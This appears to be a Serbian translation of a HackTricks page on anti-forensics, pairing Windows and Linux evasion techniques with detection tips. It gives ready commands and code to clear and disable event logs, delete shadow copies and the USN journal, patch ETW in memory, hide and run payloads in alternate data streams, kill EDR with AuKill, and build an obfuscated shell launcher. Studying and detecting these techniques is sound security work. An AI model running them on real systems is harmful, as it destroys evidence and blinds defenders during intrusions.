# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Антифорензичке технике

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Временске ознаке

Нападач може бити заинтересован за **промену временских ознака датотека** како би избегао откривање.\
Временске ознаке се могу пронаћи унутар MFT-а у атрибутима `$STANDARD_INFORMATION` \_\_ и \_\_ `$FILE_NAME`.

Оба атрибута имају 4 временске ознаке: **измене**, **приступа**, **креирања** и **измене MFT записа** (MACE или MACB).

**Windows Explorer** и други алати приказују информације из **`$STANDARD_INFORMATION`**.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp — антифорензички алат

Овај алат **мења** информације о временским ознакама унутар **`$STANDARD_INFORMATION`** **али** **не** информације унутар **`$FILE_NAME`**. Стога је могуће **идентификовати** **сумњиве** **активности**.

### Usnjrnl

**USN дневник** (дневник бројева секвенце ажурирања) је функција NTFS-а (датотечног система Windows NT) која бележи промене на волумену. Алат [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) омогућава преглед ових промена.

![TimeStomp — антифорензички алат — Usnjrnl: USN дневник (дневник бројева секвенце ажурирања) је функција NTFS-а (датотечног система Windows NT) која бележи промене на волумену. …](<../../images/image (801).png>)

Претходна слика приказује **излаз** који је приказао **алат** , где се може уочити да су на датотеци извршене неке **промене** .

### $LogFile

**Све промене метаподатака у датотечном систему бележе се** у процесу познатом као [евидентирање са уписом унапред](https://en.wikipedia.org/wiki/Write-ahead_logging). Евидентирани метаподаци чувају се у датотеци под називом `**$LogFile**`, која се налази у основном директоријуму датотечног система NTFS. Алати као што је [LogFileParser](https://github.com/jschicht/LogFileParser) могу се користити за рашчлањивање ове датотеке и препознавање промена.

![Usnjrnl — $LogFile: Све промене метаподатака у датотечном систему бележе се у процесу познатом као евидентирање са уписом унапред. Евидентирани метаподаци чувају се у датотеци под називом $LogFile, која се налази у основном…](<../../images/image (137).png>)

И овде је у излазу алата могуће видети да су **извршене неке промене**.

Истим алатом могуће је утврдити **на које време су измењене временске ознаке**:

![Usnjrnl — $LogFile: Истим алатом могуће је утврдити на које време су измењене временске ознаке](<../../images/image (1089).png>)

- CTIME: Време креирања датотеке
- ATIME: Време измене датотеке
- MTIME: Vreme izmene MFT zapisa datoteke
- RTIME: Vreme pristupa datoteci

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>Poređenje atributa `$STANDARD_INFORMATION` i `$FILE_NAME`

Drugi način da se prepoznaju sumnjivo izmenjene datoteke jeste da se uporede vremena u oba atributa i potraže **nepodudarnosti**.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanosekunde

Vremenske oznake u sistemu **NTFS** imaju **preciznost** od **100 nanosekundi**. Zato je veoma sumnjivo kada se pronađu datoteke sa vremenskim oznakama poput 2010-10-10 10:10:**00.000:0000**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace — anti-forenzički alat

Ovaj alat može da izmeni oba atributa, `$STARNDAR_INFORMATION` i `$FILE_NAME`. Međutim, od sistema Windows Vista za izmenu ovih podataka neophodan je pokrenut operativni sistem.

## <span class="translation-source-anchor" id="data-hiding"></span>Sakrivanje podataka

NFTS koristi klastere i minimalnu veličinu podataka. To znači da, ako datoteka zauzima klaster i po, **preostala polovina se nikada neće koristiti** dok se datoteka ne izbriše. Tada je moguće **sakriti podatke u tom neiskorišćenom prostoru**.

Postoje alati poput programa slacker koji omogućavaju skrivanje podataka u tom „skrivenom“ prostoru. Međutim, analizom datoteka `$logfile` i `$usnjrnl` može se utvrditi da su neki podaci dodati:

![SetMace — anti-forenzički alat — sakrivanje podataka: Postoje alati poput programa slacker koji omogućavaju skrivanje podataka u tom „skrivenom“ prostoru. Međutim, analizom datoteka $logfile i $usnjrnl može se utvrditi da...](<../../images/image (1060).png>)

Zatim je moguće preuzeti podatke iz neiskorišćenog prostora pomoću alata poput programa FTK Imager. Imajte na umu da ovakvi alati mogu sačuvati sadržaj u prikrivenom ili čak šifrovanom obliku.

## UsbKill

Ovaj alat će **isključiti računar ako otkrije bilo kakvu promenu na USB** portovima.\
Promenu je moguće otkriti pregledom pokrenutih procesa i **proverom svake pokrenute Python skripte**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Linux distribucije koje se pokreću uživo

Ove distribucije se **izvršavaju u RAM** memoriji. Moguće ih je otkriti jedino **ako je NTFS sistem datoteka montiran sa dozvolama za upis**. Ako je montiran samo sa dozvolama za čitanje, upad neće moći da se otkrije.

## <span class="translation-source-anchor" id="secure-deletion"></span>Bezbedno brisanje

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Odloženo samobrisanje u Windowsu

Pokrenuta Windows slika može biti zaključana dok je njen proces aktivan. Proces može da prepusti brisanje podređenom procesu `cmd.exe`, da upotrebi `choice` kao tajmer i da se završi pre nego što ljuska stigne do komande `del`. Odlaganje omogućava prvobitnom procesu da oslobodi ručicu ka slici; ako putanja sadrži razmake, neophodno je staviti celu putanju pod navodnike.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Kada se ovaj niz zada direktno kao argument programu `cmd.exe`, umesto da se unese u drugi interaktivni odzivnik `cmd`, upotrebite `&` umesto `^&` i `>nul` umesto `^>nul`. Ovim se uklanja stavka direktorijuma; to **nije bezbedno brisanje** i ne uklanja tragove izvršavanja, zadataka, dnevnika sistema datoteka niti druge forenzičke tragove. Potražite kratkotrajne procese `cmd.exe` čija komandna linija sadrži `choice /T`, `Del` i putanju do slike nadređenog procesa.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Konfiguracija sistema Windows

Moguće je onemogućiti nekoliko metoda evidentiranja u sistemu Windows i tako znatno otežati forenzičku istragu.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Onemogućavanje vremenskih oznaka – UserAssist

Ovaj ključ registratora čuva datume i vreme pokretanja svake izvršne datoteke od strane korisnika.

Da biste onemogućili UserAssist, potrebna su dva koraka:

1. Postavite oba ključa registratora, `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` i `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled`, na nulu da biste naznačili da želimo da onemogućimo UserAssist.
2. Obrišite podstabla registratora koja izgledaju ovako: `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Onemogućavanje vremenskih oznaka – Prefetch

Ova funkcija čuva informacije o pokrenutim aplikacijama kako bi poboljšala performanse sistema Windows. Međutim, te informacije mogu biti korisne i u forenzičkim istragama.

- Pokrenite `regedit`
- Izaberite putanju datoteke `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Kliknite desnim tasterom miša na `EnablePrefetcher` i `EnableSuperfetch`
- Izaberite Modify za svaku od njih da biste promenili vrednost sa 1 (ili 3) na 0
- Ponovo pokrenite sistem

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Onemogućavanje vremenskih oznaka – vreme poslednjeg pristupa

Svaki put kada se fascikla otvori sa NTFS volumena na Windows NT serveru, sistem **ažurira polje vremenske oznake za svaku prikazanu fasciklu**, koje se zove vreme poslednjeg pristupa. Na intenzivno korišćenom NTFS volumenu to može uticati na performanse.

1. Otvorite uređivač registratora (Regedit.exe).
2. Idite do `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Potražite `NtfsDisableLastAccessUpdate`. Ako ne postoji, dodajte ovu DWORD vrednost i postavite je na 1 da biste onemogućili ovaj proces.
4. Zatvorite uređivač registratora i ponovo pokrenite server.

### <span class="translation-source-anchor" id="delete-usb-history"></span>Brisanje istorije USB uređaja

Svi **unosi USB uređaja** čuvaju se u registratoru sistema Windows, pod ključem registratora **USBSTOR** , koji sadrži potključeve kreirane svaki put kada priključite USB uređaj na računar ili laptop. Ovaj ključ možete pronaći ovde: `KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. **Ako ga izbrišete** , izbrisaćete istoriju USB uređaja.\
Такође можете користити алатку [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) да бисте били сигурни да сте их избрисали (и да бисте их избрисали).

Друга датотека која чува информације о USB уређајима је датотека `setupapi.dev.log` у фасцикли `C:\Windows\INF`. И њу би требало избрисати.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Онемогућавање копија у сенци

**Излистајте** копије у сенци помоћу команде `vssadmin list shadowstorage`\
**Избришите** их покретањем команде `vssadmin delete shadow`

Можете их избрисати и преко графичког интерфејса пратећи кораке предложене у [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)

Да бисте онемогућили копије у сенци, пратите [кораке одавде](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows):

1. Отворите програм „Услуге“ тако што ћете након клика на дугме „Старт“ у оперативном систему Windows у поље за претрагу текста унети „services“.
2. На листи пронађите „Volume Shadow Copy“, изаберите га, а затим десним кликом отворите „Својства“.
3. У падајућем менију „Тип покретања“ изаберите „Онемогућено“, а затим потврдите промену кликом на „Примени“ и „У реду“.

Такође је могуће у регистру изменити конфигурацију која одређује које ће датотеке бити копиране у копију у сенци `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Преписивање избрисаних датотека

- Можете користити **Windows алатку**: `cipher /w:C` Ово ће навести алатку cipher да уклони све податке из доступног неискоришћеног простора на диску C.
- Можете користити и алатке као што је [**Eraser**](https://eraser.heidi.ie)

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Брисање евиденција догађаја у систему Windows

- Windows + R --> eventvwr.msc --> Проширите „Windows евиденције“ --> Кликните десним тастером миша на сваку категорију и изаберите „Обриши евиденцију“
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Онемогућавање евиденција догађаја у систему Windows

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- У одељку „Услуге“ онемогућите услугу „Windows Event Log“
- `WEvtUtil.exec clear-log` или `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>Онемогућавање $UsnJrnl

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Напредно манипулисање евидентирањем и праћењем (2023–2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>Евидентирање блокова скрипти и модула у PowerShell-у

Новије верзије система Windows 10/11 и Windows Server чувају **обимне PowerShell форензичке артефакте** у одељку
`Microsoft-Windows-PowerShell/Operational` (догађаји 4104/4105/4106).  
Нападачи могу да их онемогуће или обришу у ходу:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Бранитељи треба да прате промене тих кључева регистратора и масовно уклањање PowerShell догађаја.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>Закрпа за ETW (праћење догађаја у систему Windows)

Производи заштите крајњих тачака у великој мери се ослањају на ETW. Популарна метода заобилажења из 2024. јесте да се
закрпе `ntdll!EtwEventWrite`/`EtwEventWriteFull` у меморији тако да сваки ETW позив враћа `STATUS_SUCCESS`
без емитовања догађаја:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

Јавно доступни PoC примери (нпр. `EtwTiSwallow`) примењују исти примитив у PowerShell-у или C++-у.  
Пошто је закрпа **локална за процес**, EDR решења која раде у другим процесима могу да је не примете.<sup>[[5]](#references)</sup>
Откривање: упоредите `ntdll` у меморији са копијом на диску или поставите куку пре корисничког режима.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Оживљавање алтернативних токова података (ADS)

Током кампања злонамерног софтвера из 2023. (нпр. учитавачи групе **FIN12** ) примећено је да се бинарне датотеке друге фазе смештају
унутар ADS-а како би остале непримећене традиционалним скенерима:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Набројте токове помоћу `dir /R`, `Get-Item -Stream *` или алатке Sysinternals `streams64.exe`.
Копирањем датотеке домаћина на FAT/exFAT или путем SMB-а уклониће се скривени ток, што истражитељи могу да искористе
за опоравак садржаја.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD и „AuKill“ (2023)

Приступ Bring-Your-Own-Vulnerable-Driver сада се редовно користи за **антифорензику** у упадима са рансомвером
.  
Алатка отвореног кода **AuKill** учитава потписани, али рањиви управљачки програм (`procexp152.sys`) како би
обуставила рад EDR и форензичких сензора или их прекинула **пре шифровања и уништавања евиденција**:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Управљачки програм се затим уклања, остављајући минималне трагове.<sup>[[1]](#references)</sup>  
Мере ублажавања: омогућите Microsoft-ову листу блокираних рањивих управљачких програма (HVCI/SAC),
и упозоравајте на креирање kernel услуга из путања у које корисник може да уписује.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Антифорензика у Linux-у: самозакрпљивање и облачни C2 (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Самозакрпљивање компромитованих услуга ради смањења вероватноће откривања (Linux)
Нападачи све чешће „самозакрпљују“ услугу одмах након њеног искоришћавања, како би спречили поновно искоришћавање и сузбили откривање засновано на рањивостима. Идеја је да се рањиве компоненте замене најновијим легитимним бинарним датотекама/JAR датотекама изворног пројекта, тако да скенери пријаве да је систем закрпљен, док постојаност и C2 остају активни.<sup>[[3]](#references)</sup>

Пример: RCE рањивост Apache ActiveMQ OpenWire (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Након искоришћавања рањивости, нападачи су преузели легитимне JAR датотеке са Maven Central-а (repo1.maven.org), избрисали рањиве JAR датотеке из инсталације ActiveMQ-а и поново покренули брокер.
- Тиме је отклоњена почетна RCE рањивост, док су остали приступни механизми задржани (cron, измене SSH конфигурације, засебни C2 импланти).

Оперативни пример (илустративни)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Савети за форензику и лов на претње
- Проверите директоријуме услуга да ли су бинарне/JAR датотеке замењене непланирано:
  - Debian/Ubuntu: `dpkg -V activemq` и упоредите хешеве/путање датотека са репликама спремишта.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Потражите JAR верзије које постоје на диску, али нису у власништву менаџера пакета, као и симболичке везе ажуриране ван редовног поступка.
- Временска линија: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` ради повезивања ctime/mtime са периодом компромитовања.
- Историја љуске/телеметрија процеса: докази о коришћењу `curl`/`wget` за приступ `repo1.maven.org` или другим CDN-овима за артефакте непосредно након почетног искоришћавања.
- Upravljanje promenama: proverite ko je primenio „zakrpu” i zašto, a ne samo da li je prisutna zakrpljena verzija.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 preko usluge u oblaku sa bearer tokenima i stagerima koji otežavaju analizu
Uočene tehnike kombinovale su više dugotrajnih C2 kanala i pakovanje koje otežava analizu:<sup>[[3]](#references)</sup>
- ELF učitavači zaštićeni lozinkom, napravljeni pomoću PyInstallera, otežavaju rad u sandboxu i statičku analizu (npr. šifrovani PYZ i privremeno raspakivanje u `/_MEI*`).
  - Indikatori: rezultati pretrage pomoću `strings`, kao što su `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`.
  - Artefakti tokom izvršavanja: raspakivanje u `/tmp/_MEI*` ili na prilagođene putanje `--runtime-tmpdir`.
- C2 preko Dropboxa koji koristi OAuth Bearer tokene ugrađene u kod
  - Mrežni indikatori: `api.dropboxapi.com` / `content.dropboxapi.com` sa `Authorization: Bearer <token>`.
  - Pretražite proxy/NetFlow/Zeek/Suricata podatke radi odlaznog HTTPS saobraćaja ka Dropbox domenima sa serverskih opterećenja koja inače ne sinhronizuju datoteke.
- Paralelni/rezervni C2 preko tuneliranja (npr. Cloudflare Tunnel `cloudflared`), kako bi se zadržala kontrola ako je jedan kanal blokiran.
  - Indikatori na hostu: procesi/jedinice `cloudflared`, konfiguracija u `~/.cloudflared/*.json`, odlazni saobraćaj na portu 443 ka Cloudflare mrežnim čvorištima.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Održavanje pristupa uz postojanost i „vraćanje bezbednosnih podešavanja” (primeri za Linux)
Napadači često kombinuju samostalno zakrpljivanje sa trajnim načinima pristupa:<sup>[[3]](#references)</sup>
- Cron/Anacron: izmene šablona `0anacron` u svakom direktorijumu `/etc/cron.*/` radi periodičnog izvršavanja.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Vraćanje ojačanih SSH podešavanja: omogućavanje prijavljivanja kao root i izmena podrazumevanih školjki za naloge sa ograničenim privilegijama.
  - Potražite omogućeno prijavljivanje kao root:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Potražite sumnjive interaktivne školjke na sistemskim nalozima (npr. `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Nasumični, kratko imenovani beacon artefakti (8 slova abecede) zapisani na disk, koji se takođe povezuju sa C2 u oblaku:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Branioci treba da povežu ove artefakte sa izloženošću spoljnim mrežama i događajima zakrpljivanja usluga kako bi otkrili samostalnu sanaciju koja prikriva tragove i služi za skrivanje početne eksploatacije.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Izvršavanje ugrađene komandne školjke iz statičke binarne datoteke

Omotač skripte sa ugrađenim interpreterom i implementacijama komandi može da izvršava podržane operacije komandne školjke unutar jedne izvršne datoteke, umesto da pokreće `/bin/sh` i zasebne pomoćne procese. HimitsuShell pravi takvu statičku binarnu datoteku koja koristi musl. Za razliku od [SHc omotača](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md), njegove ugrađene komande ne moraju da pokreću hostovu komandnu školjku niti zaseban pomoćni proces. Nepodržane komande mogu da se izvrše preko sistemske komandne školjke kao rezervne opcije.<sup>[[9]](#references)</sup>

Time se smanjuje vidljivost procesa komandne školjke i podređenih poziva `execve`.<sup>[[9]](#references)</sup> Proces omotača i njegovi sistemski pozivi i dalje su vidljivi preko tačaka praćenja u jezgru, pa tvrdnju projekta da je nevidljiv čak i za praćenje na nivou jezgra ne treba shvatiti doslovno.<sup>[[9]](#references)[[11]](#references)</sup>

За документовану x86_64 верзију задржите назив улазне датотеке `launcher.sh` и копирајте је у контејнер пре компајлирања. Излазна датотека је `safeLauncher`:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

Јавна скрипта `compile.sh` шифрује скрипту алгоритмом AES-256-CTR, шифрује вредност истека и међукључеве/IV-ове алгоритмом AES-256-CBC, претвара шифроване датотеке у C низове помоћу `xxd -i` и повезује их са `lib.bc` користећи `-static -s`. Коначни кључ за шифровање и IV су такође уграђени, тако да ово пружа отпорност на површно статичко издвајање, а не тајну која се никада не може открити.<sup>[[10]](#references)</sup>

Подразумевани LLVM пролази су `-sobf` и `-sub`. Уредите `/var/work/compile.sh` пре изградње да бисте омогућили документоване алтернативе, попут изравнавања контролног тока (`fla`) или лажног контролног тока (`bcf`).<sup>[[9]](#references)[[10]](#references)</sup>

Пре него што се ослоните на овај омотач, проверите компатибилност скрипти: пројекат циља синтаксу POSIX љуске, упозорава да Bash/Zsh скрипте можда неће радити и наводи да се за команде које нису у његовом уграђеном скупу позива системска љуска.<sup>[[9]](#references)</sup>

За анализу изравнаног контролног тока погледајте [заобилажење изравнатог контролног тока помоћу уског исечка извршавања](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Sophos X-Ops – AuKill: рањиви драјвер претворен у оружје за онемогућавање EDR-а (март 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – Закрпљивање EtwEventWrite ради прикривености: откривање и лов на претње (јун 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Закрпљивање ради постојаности: како се злонамерни софтвер DripDropper за Linux шири кроз облак](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – Apache ActiveMQ OpenWire – udaljeno izvršavanje koda (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Скривање вашег .NET-а – ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Откривање варијанте SectopRAT-а уграђене у легитиман софтвер](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – команда choice](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – команда del](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [README за HimitsuShell](https://github.com/HimitsuShell/HimitsuShell)
- [10] [Скрипта за изградњу HimitsuShell-а](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Хистограми догађаја Linux кернела и праћење системских позива](https://docs.kernel.org/trace/histogram.html)
